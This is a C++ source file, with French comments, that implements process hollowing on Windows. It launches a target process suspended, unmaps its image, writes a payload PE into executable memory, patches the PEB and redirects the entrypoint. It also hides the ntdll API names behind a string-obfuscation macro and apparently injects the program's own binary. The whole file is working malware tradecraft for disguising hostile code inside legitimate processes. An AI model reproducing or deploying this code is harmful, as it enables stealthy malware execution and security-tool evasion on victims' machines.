#include "hollow.hpp"
#include "xstr.hpp"
#include <winternl.h>
#include <fstream>

namespace hollow {

std::vector<uint8_t> load_self() {
    char path[MAX_PATH];
    GetModuleFileNameA(nullptr, path, MAX_PATH);
    std::ifstream f(path, std::ios::binary);
    return {std::istreambuf_iterator<char>(f), {}};
}

bool hollow_into(const std::string& target, const std::vector<uint8_t>& payload) {
    STARTUPINFOA si{}; si.cb = sizeof(si);
    PROCESS_INFORMATION pi{};

    if (!CreateProcessA(target.c_str(), nullptr, nullptr, nullptr,
                        FALSE, CREATE_SUSPENDED, nullptr, nullptr, &si, &pi))
        return false;

    CONTEXT ctx{}; ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &ctx);

    // ImageBase depuis PEB (x64: RDX+0x10)
    ULONG_PTR img_base_addr = ctx.Rdx + 0x10;
    ULONG_PTR img_base = 0;
    ReadProcessMemory(pi.hProcess,
                      reinterpret_cast<LPCVOID>(img_base_addr),
                      &img_base, sizeof(img_base), nullptr);

    // Unmap l'image originale
    typedef NTSTATUS(WINAPI* NtUnmap_t)(HANDLE, PVOID);
    auto NtUnmap = reinterpret_cast<NtUnmap_t>(
        GetProcAddress(LoadLibraryA(XS("ntdll.dll").c_str()),
                       XS("NtUnmapViewOfSection").c_str()));
    if (NtUnmap) NtUnmap(pi.hProcess, reinterpret_cast<PVOID>(img_base));

    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(payload.data());
    auto* nt  = reinterpret_cast<const IMAGE_NT_HEADERS*>(
        payload.data() + dos->e_lfanew);

    // Alloue à l'ImageBase souhaitée
    LPVOID remote = VirtualAllocEx(
        pi.hProcess,
        reinterpret_cast<LPVOID>(nt->OptionalHeader.ImageBase),
        nt->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!remote)
        remote = VirtualAllocEx(pi.hProcess, nullptr,
                                nt->OptionalHeader.SizeOfImage,
                                MEM_COMMIT | MEM_RESERVE,
                                PAGE_EXECUTE_READWRITE);
    if (!remote) { TerminateProcess(pi.hProcess, 0); return false; }

    // Headers
    WriteProcessMemory(pi.hProcess, remote,
                       payload.data(),
                       nt->OptionalHeader.SizeOfHeaders, nullptr);

    // Sections
    auto* sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (!sec->SizeOfRawData) continue;
        WriteProcessMemory(pi.hProcess,
            reinterpret_cast<uint8_t*>(remote) + sec->VirtualAddress,
            payload.data() + sec->PointerToRawData,
            sec->SizeOfRawData, nullptr);
    }

    // Update ImageBase dans PEB
    WriteProcessMemory(pi.hProcess,
                       reinterpret_cast<LPVOID>(img_base_addr),
                       &remote, sizeof(remote), nullptr);

    // Redirige entrypoint
    ULONG_PTR ep = reinterpret_cast<ULONG_PTR>(remote)
                 + nt->OptionalHeader.AddressOfEntryPoint;
    ctx.Rcx = ep;
    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return true;
}

} // namespace hollow